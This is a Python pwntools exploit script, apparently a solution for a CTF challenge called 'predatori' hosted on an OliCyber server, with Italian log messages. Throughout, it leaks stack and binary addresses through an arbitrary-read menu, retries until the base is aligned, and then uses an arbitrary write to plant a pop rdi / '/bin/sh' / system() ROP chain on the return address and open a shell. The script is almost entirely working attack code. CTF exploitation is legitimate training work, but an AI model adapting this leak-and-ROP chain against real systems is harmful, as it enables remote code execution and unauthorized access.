from pwn import *

# Offset & gadget
base_offset = 0xb6a0
system_offset = 0x0000000000011d50   # system@libc
binsh_offset = 0x8ebb5               # /bin/sh
pop_rdi_offset = 0x00000000000099d1  # pop rdi; ret;

for attempt in range(100):
    try:
        p = remote("predatori.challs.olicyber.it", 15006)
        # p = process("./predatori")  

        log.info(f"[+] Tentativo {attempt+1}/100")

        # (stack)
        p.sendafter(b"3) Esci", b"1")
        p.sendafter(b"Indirizzo: \n", b"\x20")

        data = p.recvuntil(b"LeggiCosaDove", timeout=5)
        data = data.strip(b"[*] Proc...\n").strip(b"1) LeggiCosaDov")
        address1 = u64(data.ljust(8, b"\x00"))
        log.info(f"Stack leak: {hex(address1)}")

        p.sendafter(b"3) Esci", b"1")
        p.sendafter(b"Indirizzo: \n", p64(address1))

        data = p.recvuntil(b"LeggiCosaDove", timeout=5)
        data = data.strip(b"proc..\n").strip(b"1) LeggiCosaDov")
        address = u64(data.ljust(8, b"\x00"))
        log.info(f"Leaked address: {hex(address)}")

        program_base = address - base_offset

        if hex(program_base).endswith("000"):
            log.success("Win! Base trovata correttamente!")
            log.success(f"Program base: {hex(program_base)}")
            stack_leak = address1
            break
        else:
            log.failure("Base non allineata, riprovo...")
            p.close()
            continue

    except Exception as e:
        log.failure(f"Errore nel tentativo {attempt+1}: {e}")
        try:
            p.close()
        except:
            pass
        continue

else:
    log.critical("Impossibile trovare la base dopo 100 tentativi!")
    exit(1)

system_addr = program_base + system_offset
binsh_addr = program_base + binsh_offset
pop_rdi_addr = program_base + pop_rdi_offset

log.success(f"system()   @ {hex(system_addr)}")
log.success(f"/bin/sh    @ {hex(binsh_addr)}")
log.success(f"pop rdi; ret @ {hex(pop_rdi_addr)}")

return_addr = stack_leak + 0x8   

try:
    # /bin/sh
    p.sendafter(b"3) Esci", b"2")
    p.sendafter(b"Indirizzo: \n", p64(return_addr + 0x8))
    p.sendafter(b"Quanti bytes: \n", b"8")
    p.sendafter(b"Cosa vuoi scrivere?\n", p64(binsh_addr))

    # system()
    p.sendafter(b"3) Esci", b"2")
    p.sendafter(b"Indirizzo: \n", p64(return_addr + 0x10))
    p.sendafter(b"Quanti bytes: \n", b"8")
    p.sendafter(b"Cosa vuoi scrivere?\n", p64(system_addr))

    # pop rdi; ret
    p.sendafter(b"3) Esci", b"2")
    p.sendafter(b"Indirizzo: \n", p64(return_addr))
    p.sendafter(b"Quanti bytes: \n", b"8")
    p.sendafter(b"Cosa vuoi scrivere?\n", p64(pop_rdi_addr))

    p.sendline(b"3")   

    log.success("Payload inviato! Shell in arrivo...")
    p.interactive()

except Exception as e:
    log.critical(f"Errore durante lo sfruttamento: {e}")
    p.close()